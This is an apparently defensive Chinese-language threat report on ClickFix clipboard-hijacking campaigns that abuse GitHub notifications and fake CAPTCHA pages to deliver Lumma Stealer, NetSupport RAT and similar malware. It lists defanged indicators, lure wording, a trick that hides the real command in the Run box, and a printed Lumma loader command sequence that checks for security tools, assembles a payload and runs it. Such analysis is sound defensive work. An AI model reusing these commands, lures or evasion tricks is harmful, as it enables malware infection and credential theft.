# [事件] 仿冒 GitHub 安全漏洞通知借剪贴板劫持诱导开发者执行恶意命令

* **攻击类型**：ClickFix / Pastejacking 剪贴板劫持命令诱导（滥用 GitHub 合法 Issue/评论邮件通知发送伪造安全漏洞警报 + 开源 `reCAPTCHA Phish` 假验证页 + 隐藏注释遮蔽 PowerShell/`mshta` 指令）投递 Lumma Stealer 等窃密器与远控木马
* **活跃时间与地区**：2024 年 3 月至 2025 年 5 月持续演进（GitHub 安全漏洞通知活动发现于 2024 年 9 月 18 日，当月 Proofpoint 监测到的 ClickFix 活动数达 15 起峰值；同期覆盖 2024 年 9–10 月瑞士、乌克兰及全球浪潮，以及 2025 年 3–5 月 Unit 42 协助处置近十起企业应急响应）；波及全球高科技、金融、制造、零售、政府、法律、能源、汽车、医疗、电信与采矿等行业；仅 2024 年 9 月 GitHub 仿冒通知单一活动即波及全球**至少 300 家机构**
* **涉事软件与样本**：
  * **滥用平台与伪装载体**：GitHub 合法仓库 Issue/评论邮件通知系统（`reCAPTCHA Phish` 开源钓鱼套件）、ClearFake 恶意 JS 框架（早期仿冒 Google Chrome `"Aw, Snap!"` 根证书修复弹窗）、Swiss 电商平台 Ricardo 仿冒页、DocuSign（`docusign.sa[.]com`、`doccsign.it[.]com`、`dosign.it[.]com`）、Okta（`oktacheck.it[.]com`）、ChatGPT 提示词生成器 `PromtCraft`（`promtcraft[.]online`）、IP Logger 仿冒域名（`iplogger[.]co`）
  * **恶意家族与加载器**：Lumma Stealer（含 AutoIt 加载器 `PartyContinued.exe` + `Boat.pst`）、NetSupport RAT（`client32.exe`，由合法 `jp2launcher.exe` 侧载 `msvcp140.dll` 或 `filezilla.exe` 侧载 `libsqlite3-0.dll`）、Latrodectus（`libcef.dll`）、Brute Ratel C4、AsyncRAT / PureLog Stealer、XWorm（带 HVNC 插件与 `SharpHide` 隐藏注册表持久化）、Lucky Volunteer
  * **载荷 URL 与 C2 基础设施**：
    * **GitHub 通知活动（2024-09-18）**：载荷 URL `hxxps://github-scanner[.]com/l6E.exe`；Lumma Stealer C2：`eemmbryequo[.]shop`、`reggwardssdqw[.]shop`、`relaxatinownio[.]shop`、`tesecuuweqo[.]shop`、`tendencctywop[.]shop`、`licenseodqwmqn[.]shop`、`keennylrwmqlw[.]shop`、`hxxps://steamcommunity[.]com/profiles/76561199724331900`
    * **ChatGPT 恶意广告活动（2024-10-19）**：`promptcraft[.]online` / `promtcraft[.]online`、`hxxp://185[.]147[.]124[.]40/Capcha[.]html`、XWorm C2 `185[.]147[.]124[.]40:4404`
    * **其他关联活动**：`hxxps://ricardo[.]aljiri[.]es/ricardo/captchaV4DE/`、`185[.]91[.]69[.]119`（AsyncRAT）；`Greshunka[.]com`、`Tiguanin[.]com`、`Bazarunet[.]com`、`92[.]118[.]112[.]130`、`193[.]124[.]185[.]116`、`193[.]124[.]185[.]117`、`hxxp://188[.]119[.]113[.]152/x64_stealth[.]dll`、`rilomenifis[.]com`、`isomicrotich[.]com`（Brute Ratel / Latrodectus）；`hxxp://31[.]214[.]157[.]49/A6DxMijz_hdKR2Jol_PIMar1Q8[.]txt`、`hxxp://31[.]214[.]157[.]49/chrome[.]zip`、`hxxp://178[.]215[.]224[.]252/v10/ukyh[.]php`（疑似 UAC-0050 / Lucky Volunteer）；`iplogger[.]co`、`stuffgull[.]top`、`sumeriavgv[.]digital`、`pub-*.r2[.]dev`（2025 Lumma）；`80.77.23[.]48`、`mh-sns[.]com`、`lasix20[.]com`、`loyalcompany[.]net`、`leocompany[.]org`、`mhousecreative[.]com`（2025 NetSupport RAT）；`webbs[.]live`、`diab[.]live`、`mhbr[.]live`、`heyues[.]live` 等 `.live` 域（2025 Latrodectus）
  * **样本 SHA-256 哈希**：
    * GitHub 活动 Lumma Stealer：`d9ab6cfa60cc75785e31ca9b5a31dae1c33022bdb90cb382ef3ca823c627590d`、`d737637ee5f121d11a6f3295bf0d51b06218812b5ec04fe9ea484921e905a207`
    * 瑞士 Ricardo 活动疑似 AsyncRAT：`5d5b4f259ef3b3d20f6ef1a63def6dee9326efe2b7b7b7e474008aa978f1f19b`、`e726d3324ca8b9a8da4d317c5d749dd0ad58fd447a2eb5eee75ef14824339cd5`
    * Unit 42 2025 年样本：Lumma `PartyContinued.exe` `2bc23b53bb76e59d84b0175e8cba68695a21ed74be9327f0b6ba37edc2daaeef`、`Boat.pst` `06efe89da25a627493ef383f1be58c95c3c89a20ebb4af4696d82e729c75d1a7`；Latrodectus `libcef.dll` `5809c889e7507d357e64ea15c7d7b22005dbf246aefdd3329d4a5c58d482e7e1`、PowerShell 下载器 `52e6e819720fede0d12dcc5430ff15f70b5656cbd3d5d251abfc2dcd22783293`、JS 下载器 `57e75c98b22d1453da5b2642c8daf6c363c60552e77a52ad154c200187d20b9a` 与 `33a0cf0a0105d8b65cf62f31ec0a6dcd48e781d1fece35b963c6267ab2875559`；NetSupport `data_3.bin` `5C762FF1F604E92ECD9FD1DC5D1CB24B3AF4B4E0D25DE462C78F7AC0F897FC2D`、`data_4.bin` `9DCA5241822A0E954484D6C303475F94978B6EF0A016CBAE1FBA29D0AED86288`、`msvcp140.dll` `CBAF513E7FD4322B14ADCC34B34D793D79076AD310925981548E8D3CFF886527`、`libsqlite3-0.dll` `506ab08d0a71610793ae2a5c4c26b1eb35fd9e3c8749cd63877b03c205feb48a`、`client32.exe` `3ACC40334EF86FD0422FB386CA4FB8836C4FA0E722A5FCFA0086B9182127C1D7`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（借 GitHub 合法通知与多渠道诱饵精准触达开发者及企业用户）

* **行为序列与强迫交互**：
  1. **GitHub 通知滥用主案（2024 年 9 月 18 日）**：攻击者直接在目标或开源 GitHub 仓库中发表评论或创建 Issue，触发 GitHub 平台的合法邮件通知机制；仓库所有者、Issue 创建者及相关协作者随即收到来自真实 GitHub 发信系统的邮件通知，而邮件正文嵌入攻击者伪造的“GitHub 安全漏洞警报”及指向高仿站点的链接（该波次配合 `reCAPTCHA Phish` 开源工具包于 9 月中旬公开后几天内迅速爆发，Proofpoint 当月监测到的 ClickFix 活动数量冲至 15 起峰值）。
  2. **同期并行多路引流形态**：
     * **无链接纯文本更新邮件（2024-09-05）**：伪装安全代理发送不含链接和附件的“重要软件更新”邮件，直接要求收件人手动复制编码 PowerShell 到终端运行以修复未具名“软件”漏洞（解压密码 `"fJgGDNG_yudnt4YBJtYJfnJ"` 后投递 NetSupport）。
     * **恶意广告与水坑入侵（2024-10 至 2025-05）**：在大型科技媒体通过 Outbrain 广告位投放 `"Unlock the Power of ChatGPT"` 诱饵跳转 `promtcraft[.]online`；或借助 ClearFake 入侵合法站点，将访客重定向至仿冒 DocuSign（`docusign.sa[.]com`）、Okta（`oktacheck.it[.]com`）及假 CAPTCHA 页面。
     * **HTML 附件与本地化钓鱼（2024-09 至 2024-10）**：发送以 `Report_` 或 `scan_doc_` 开头的 HTML 附件（Brute Ratel C4 / Latrodectus），或仿冒瑞士 Ricardo 电商的德语页面与针对乌克兰机构的乌克兰语压缩 HTML 附件。
* **真实诱骗原话 / 界面文案**：

> **【GitHub 通知与同期诱饵发件/广告文案】**
> * **【原文转述话术】**：GitHub 评论与 Issue 触发的邮件通知伪装成来自 GitHub 官方的“安全漏洞（Security Vulnerability）”警报，诱导接收者点击链接前往验证修复。
> * `"From: Security Agent <resizenreyl6@web[.]de>"` / `"Subject: Important Software Update: Action Required."`（发件人：安全代理 / 主题：重要软件更新：需要立即操作 —— 2024 年 9 月 NetSupport 诱饵邮件）
> * `"Unlock the Power of ChatGPT"`（释放 ChatGPT 的强大能力 —— 2024 年 10 月科技媒体 Outbrain 恶意广告引流文案）

![阶段 1 实景（报告原图）：2024 年 3 月至 10 月监测到的 ClickFix 活动数量趋势图，9 月 GitHub 与假 CAPTCHA 浪潮期间达到 15 起峰值](../assets/report_screenshots/p4_cf/www-proofpoint-com-8d76d717ce_4d0e95f1.png)

#### 阶段 2：高仿验证页与错误弹窗触发剪贴板劫持（Pastejacking）

* **行为序列与强迫交互**：
  1. 开发者点击 GitHub 通知链接后进入高仿 GitHub 安全页面，页面加载由开源工具 `reCAPTCHA Phish` 定制的 `"Verify You Are Human"` 假人机验证界面（Unit 42 指出同类站点亦利用 ClearFake 框架调用 `unsecuredCopyToClipboard` 函数，甚至在 JS 源码中留有俄语注释及疑由 LLM 生成的解释注释）。
  2. 早期 ClearFake 变体则弹出高仿 Google Chrome `"Aw, Snap!"` 网页崩溃框，谎称需安装根证书才能正常显示网页，诱导点击 `"Copy"` 或 `"How to fix"` 按钮（同期 `Report_` / `scan_doc_` HTML 附件弹窗则提供 `"Solution"` 或 `"How to fix"` 按钮）。
  3. 用户一旦点击验证复选框或修复按钮，恶意 JavaScript 立即触发剪贴板劫持（Pastejacking），将一段高度混淆的 PowerShell 或 `mshta` 下载执行命令静默写入系统剪贴板。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Google Chrome 崩溃修复弹窗原话（ClearFake 早期变体，核验自报告原图）】**
> * `"Aw, Snap! Something went wrong while displaying this webpage."`（哎呀，崩溃了！显示此网页时出现问题。）
> * `"To display this web page correctly, please install the root certificate. Click the "Fix it" button and follow the further instructions."`（为正确显示此网页，请安装根证书。点击 "Fix it" 按钮并遵循后续指引。）
> * `"Copy the code"` / `"Copy"` / `"Open video instruction"` / `"Reload page"` / `"How to fix"`（复制代码 / 复制 / 打开视频教程 / 重新加载页面 / 如何修复）
>
> **【高仿验证页与附件弹窗触发文案】**
> * `"Verify You Are Human"`（验证您是人类 —— `reCAPTCHA Phish` 假验证复选框）
> * `"Solution"` / `"How to fix"`（解决方案 / 如何修复 —— HTML 附件弹窗按钮）

![阶段 2 实景（报告原图）：ClearFake 早期仿冒 Google Chrome "Aw, Snap!" 假根证书错误弹窗及复制运行 PowerShell 引导界面](../assets/report_screenshots/p4_cf/www-proofpoint-com-8d76d717ce_92d851f5.png)

#### 阶段 3：隐藏文本遮蔽与运行框/终端强迫执行（`Win + R` / `Win + X`）

* **行为序列与强迫交互**：
  1. **尾部伪装字符串遮蔽命令视野**：在 GitHub 通知活动及 Unit 42 追踪的 Latrodectus 活动中，攻击者在写入剪贴板的超长恶意命令最末尾拼接一段伪装成验证码或人机核验编号的注释（如 `Cloud Identificator: 2031` 或假 reCAPTCHA 确认消息）。当受害者将剪贴板内容粘贴到空间狭小的 Windows `Win + R` 运行框时，前端真正的恶意下载命令被向左挤出可视区域，运行框内仅显示看似合法的验证结尾文本。
  2. **双快捷键规避策略**：除传统的 `Win + R`（会留下 `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` 注册表痕迹）外，部分变体（如 ClearFake Chrome 弹窗与 2025 年 3 月 Havoc 变体）引导受害者右键开始菜单或按 `Win + X` 打开 Windows PowerShell / Terminal 窗口并右键粘贴执行，借此绕过 `RunMRU` 审计取证。
* **真实诱骗原话 / 界面文案**：

> **【弹窗操作指引与命令尾部遮蔽伪装文案】**
> * `"1. Right-click the Start button and run "Windows PowerShell" ("Windows Terminal")."`（1. 右键点击开始按钮并运行 "Windows PowerShell"（"Windows Terminal"）。）
> * `"2. Right-click in the console window. Wait for the operation to complete and reload the page."`（2. 在控制台窗口中右键点击。等待操作完成并重新加载页面。）
> * `"Cloud Identificator: 2031"`（云端标识符：2031 —— 置于剪贴板指令末尾用于遮蔽真实命令的注释文案）

#### 阶段 4：载荷落地、DLL 侧载/AutoIt 组装与开发者资产窃密

* **行为序列与强迫交互**：
  1. **GitHub 通知主案（Lumma Stealer）**：受害者执行粘贴的 PowerShell 命令后，后台从 `hxxps://github-scanner[.]com/l6E.exe` 下载并运行可执行文件，感染 Lumma Stealer，回连 `.shop` 域名及伪装成 Steam 个人资料页（`steamcommunity[.]com/profiles/76561199724331900`）的 C2 节点，批量窃取开发者浏览器凭证、加密资产及环境敏感信息（全案至少波及 300 家机构）。
  2. **2025 年 Unit 42 追踪的三大演进落地机制**：
     * **Lumma Stealer（`iplogger[.]co` + AutoIt 拼装）**：受害者运行单次标识 `mshta xxxx[.]co/xxxxxx =+\xxx` 后跳转至仿冒 `iplogger[.]co`，下载 Base64 PowerShell 并从 Cloudflare R2（`pub-*.r2[.]dev`）拉取 `PartyContinued.exe`；其先用 `tasklist | findstr` 探测 `opssvc`、`wrsa`、`bdservicehost`、`SophosHealth`、`AvastUI`、`AVGUI`、`nsWscSvc`、`ekrn` 等安全软件进程，再用 `extrac32 /Y /E Boat.pst` 释放碎片文件，通过 `set /p ="MZ"` 与 `copy /b` 将多个碎片拼装成 `Slovenia[.]com`（实为 `AutoIt3.exe`）与 `.a3x` 载荷 `G`，最终执行 `start Slovenia[.]com G` 窃密外传至 `sumeriavgv[.]digital`。
     * **NetSupport RAT（合法进程侧载加密 Loader）**：伪装 Okta/DocuSign 的 ClickFix 页面调用 `cmd.exe` 下载 ZIP 至 `%APPDATA%/Local/Temp/` 并启动合法 JRE 组件 `jp2launcher.exe`（或 `filezilla.exe`），侧载恶意 `msvcp140.dll`（或 `libsqlite3-0.dll`）；DLL 使用滚动 XOR 密钥 `https://google[.]com/` 解密 `data_3.bin` 与 `data_4.bin` 注入子进程，再从 `80.77.23[.]48` 拉取 NetSupport 主程序 `client32.exe` 落地 `C:\ProgramData\SecurityCheck_v1\` 并创建登录自启计划任务。
     * **Latrodectus & XWorm 变体**：Latrodectus 链通过 `curl.exe` 拉取含 `var_Apple_Palantir38`、`func_Slack_encryption84` 等逼真伪装变量名的 JS 下载器（`la.txt`），经 `msiexec.exe` 释放 `libcef.dll` 借合法程序侧载注入 Shellcode；而 ChatGPT 恶意广告链则借 `mshta` 运行受 ProtWare HTML Guardian 混淆的页面，经 `RegAsm` 内存运行带 HVNC 的 XWorm 并调用 `SharpHide` 创建隐藏注册表自启项。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的对话话术。

---

### 真实样本静态逆向与代码对抗特征

* **网页端剪贴板注入与反分析手段**：
  * ClearFake / 仿冒 DocuSign 页面通过 JavaScript 函数 `unsecuredCopyToClipboard` 注入编码 PowerShell 命令，脚本内含俄语开发注释；ChatGPT 恶意广告变体同样在 `reCAPTCHA Phish` JS 代码中留有疑由 LLM 生成的俄语解释注释，并用 ProtWare HTML Guardian Personal Edition 对 HTA/HTML 进行加密混淆。
  * `Report_` / `scan_doc_` HTML 附件通过**在 HTML 主体中反转字符串**（reversing strings in the HTML body）逃避静态关键字扫描；Latrodectus JS 下载器则放弃早期的乱码膨胀，改用大量仿冒大型科技企业语义的垃圾 JSON 变量（如 `var_Apple_Palantir38`、`func_Slack_encryption84`）干扰静态启发式分析。
* **Lumma Stealer（`PartyContinued.exe` / `Boat.pst`）片段二进制拼装命令行**：
  ```cmd
  tasklist | findstr /I "opssvc wrsa"
  tasklist | findstr "bdservicehost SophosHealth AvastUI AVGUI nsWscSvc ekrn"
  cmd /c md 386354
  extrac32 /Y /E Boat.pst
  set /p ="MZ" > 386354\Slovenia[.]com <nul
  findstr /V "Tr" Bell >> 386354\Slovenia[.]com
  cmd /c copy /b 386354\Slovenia[.]com + Sewing + Monetary + Covered + Health + Loss + Intel + Escape + Tramadol + Apparatus 386354\Slovenia[.]com
  cmd /c copy /b ..\Presently.pst + ..\Instantly.pst + ..\Roy.pst + ..\Tolerance.pst + ..\Mailto.pst + ..\Marco.pst + ..\Mint.pst G
  start Slovenia[.]com G
  choice /d y /t 5
  ```
* **NetSupport RAT 侧载 Loader（`msvcp140.dll` / `libsqlite3-0.dll`）逆向特征**：
  * 由 `jp2launcher.exe`（或 `filezilla.exe`）侧载后，在栈上逐字节构造后续代码并动态解析 API，构造 `curl.exe` 命令下载 `data_3.bin` 与 `data_4.bin`；随后在内存中以字符串 `https://google[.]com/` 作为滚动 XOR 密钥解密，向 `jp2launcher.exe` 子进程注入 Shellcode（`data_4.bin`）并加载 PE（`data_3.bin`），请求 `hxxp[:]//80.77.23[.]48/service/settings/5702b2a25802ff1b520c0d1e388026f8074e836d4e69c10f9481283f886fd9f4`（携带定制 User-Agent）在内存中解压部署 `client32.exe`（互斥体 `nx0kFgSPY8SDVhOMjmNgW`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ClickFix Malware & Social Engineering Threat Grows - Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/security-brief-clickfix-social-engineering-technique-floods-threat-landscape)
  * [Fix the Click: Preventing the ClickFix Attack Vector - Palo Alto Networks Unit 42](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector)
